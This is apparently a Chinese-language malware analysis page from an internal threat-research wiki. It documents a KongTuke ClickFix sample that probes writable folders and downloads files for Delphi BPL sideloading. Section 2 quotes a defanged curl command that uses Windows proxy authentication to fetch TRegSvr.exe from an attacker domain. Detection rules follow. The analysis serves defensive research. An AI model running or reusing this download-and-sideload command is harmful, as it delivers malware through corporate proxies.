---
type: sample-analysis
title: "Windows 2026-09 KongTuke（首次入库 FileFix/ClickFix 顶流集群）企业代理穿透载荷（curl --proxy-negotiate 下载 Borland TRegSvr.exe + vclimg370.bpl 实施 Delphi BPL 侧载实样）"
track: "ClickFix"
platform: "Windows"
family: "KongTuke-BPLSideload-Batch"
sha256: "6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389"
sample_date: "2026-09-23"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/6bb845dfe223a23c/6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.ps1"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.zip"
parent_page: "[事件] KongTuke与SocGholish跨端切流FileFix与CrashFix及篡改Figma投毒.md"
attack_surface: ["Windows-ClickFix-KongTuke", "Windows-Delphi-BPL-Sideloading"]
coercion_mechanisms: ["kongtuke-clickfix-filefix-compromised-site-lure"]
evasion_techniques: ["curl-proxy-negotiate-anyauth-enterprise-proxy-bypass", "borland-tregsvr-vclimg370-bpl-sideloading", "writable-themes-dir-probe"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
---

# Windows 2026-09 KongTuke（首次入库 FileFix/ClickFix 顶流集群）企业代理穿透载荷（curl --proxy-negotiate 下载 Borland TRegSvr.exe + vclimg370.bpl 实施 Delphi BPL 侧载实样）

> 归属主线：`ClickFix` | 平台：`Windows` | 家族：`KongTuke-BPLSideload-Batch` | 关联事件页：[[[事件] KongTuke与SocGholish跨端切流FileFix与CrashFix及篡改Figma投毒]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389` |
| **归档 SHA-256（MalwareBazaar）** | `6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389` |
| **原始样本名 / 格式 / 体积** | `b` / `ps1` / `2,308` bytes |
| **捕获时间 / 家族标签** | `2026-09-23` / `KongTuke-BPLSideload-Batch` |
| **本地解压样本路径（永久留存）** | [6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.ps1](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/6bb845dfe223a23c/6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.ps1) |
| **本地原始加密归档（永久留存）** | [6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/6bb845dfe223a23c4c891c0031fc1fb63812ba2bf560148a3a81e288710df389.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-09-23 实时捕获的 **全库首例 `KongTuke`（TAG-124 / LandUpdate808 关联顶流 ClickFix/FileFix 分发集群）实样**（2,277 字节批处理，同日另见 `appkey5484[.]com` 变体 `e9f8f009`）。样本呈现出高度面向政企内网环境的工程化打磨：（1）先向 `%APPDATA%\Microsoft\Windows\Themes` 与 `%LOCALAPPDATA%` 试写临时标记 `~$w` 探测可写隐藏目录；（2）调用系统自带 **`curl.exe --ssl-no-revoke --proxy-negotiate --proxy-anyauth -U :`** 显式启用当前 Windows 域账户的 Kerberos/NTLM 认证无缝穿透企业 HTTP 代理网关与 SSL 吊销检查；（3）放弃烂大街的普通 DLL 侧载，转而下载合法 Delphi 组件 **`TRegSvr.exe`** 与恶意 Delphi 运行时包 **`vclimg370.bpl`**（来自 `hxxps://webguard5639[.]com/ue?t=BRNoH0D0&f=e` / `f=b&n=3`），通过冷门 **Delphi `.bpl` 包侧载**隐蔽执行内存载荷！

### 实测字节级取证证据
- 企业代理认证穿透 + Delphi BPL 侧载铁证：`curl[.]exe --ssl-no-revoke --proxy-negotiate --proxy-anyauth -U : -so '%d%\TRegSvr[.]exe' 'hxxps://webguard5639[.]com/ue?t=BRNoH0D0&f=e'` + 同步落地 `vclimg370[.]bpl`。

## 3. 端到端诱骗与执行链条

被黑网站注入 `KongTuke` 假验证/FileFix 诱骗执行 -> 探测 `%APPDATA%\...\Themes` 可写路径 -> 借 `curl --proxy-negotiate` 穿透企业代理下载 `TRegSvr.exe`+`vclimg370.bpl` -> 启动 Delphi BPL 侧载植入远控/窃密器。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对脚本结合 `--proxy-negotiate --proxy-anyauth -U :` 与落地 `%APPDATA%\...\Themes\*.bpl` 100% 静态判黑；`HSDR` 阻断系统 `Themes` 目录启动白程序加载同目录未签名 `.bpl` 模块。
